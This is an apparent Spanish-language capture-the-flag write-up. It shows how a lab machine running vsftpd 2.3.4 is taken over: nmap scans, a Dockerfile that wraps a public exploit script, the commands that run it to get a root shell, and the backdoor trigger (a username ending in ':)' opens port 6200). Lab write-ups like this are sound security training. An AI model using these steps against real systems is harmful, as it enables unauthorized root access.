# FirstHacking

Dificultad: Muy fácil

## Reconocimiento

```bash
ping -c 1 172.17.0.2
```

> PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.\
> 64 bytes from 172.17.0.2: icmp\_seq=1 ttl=64 time=0.151 ms
>
> \--- 172.17.0.2 ping statistics ---\
> 1 packets transmitted, 1 received, 0% packet loss, time 0ms\
> rtt min/avg/max/mdev = 0.151/0.151/0.151/0.000 ms

**TTL=64** → Posible sistema Linux

Host activo y respondiendo

```
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2
```

**Puertos abiertos:**

* **21/tcp** - FTP

```
nmap -sCV -p21 172.17.0.2
```

**Servicios detectados:**

* 21/tcp open ftp vsftpd 2.3.4

## Explotación

Quizás tenga alguna vulnerabilidad, y efectivamente la tiene si lo miramos con **searchsploit**:

> vsftpd 2.3.4 - Backdoor Command Execution

Podemos activar un backdoor de la máquina. Nos montamos una utilidad en **Docker** y esto es lo que se consigue:

```docker
# Dockerfile
FROM python:3.9-slim

# Instalar dependencias necesarias
RUN apt-get update && apt-get install -y \
    telnet \
    && rm -rf /var/lib/apt/lists/*

# Copiar script (usa el nombre correcto del archivo)
COPY 49757.py /app/49757.py
WORKDIR /app

# Hacerlo ejecutable
RUN chmod +x 49757.py

# Entrypoint: permite pasar argumentos directamente
ENTRYPOINT ["python", "49757.py"]
```

```sh
docker build -t vsftpd-exploit .
docker run -it --rm vsftpd-exploit 172.17.0.2
```

## Escalada

Ni hace falta porque estamos ya con **root**. Ejecutando lo anterior simplemente:

> Success, shell opened
>
> Send `exit` to quit shell
>
> whoami&#x20;
>
> root

¡Hecho!

La curiosidad yace en que vsFTPd, cuyo nombre significa "Very Secure FTP Daemon", tuvo en 2011 su versión 2.3.4 comprometida con un backdoor intencional que se activaba usando un usuario con un smiley (`nergal:)`), donde cualquier contraseña después de este comando mágico abría un shell remoto en el puerto 6200, demostrando irónicamente que hasta el software que promete ser ultra-seguro puede esconder puertas traseras absurdamente simples pero devastadoras, todo envuelto en el misterio de nunca saberse quién insertó este "huevo de pascua" malicioso en el código.
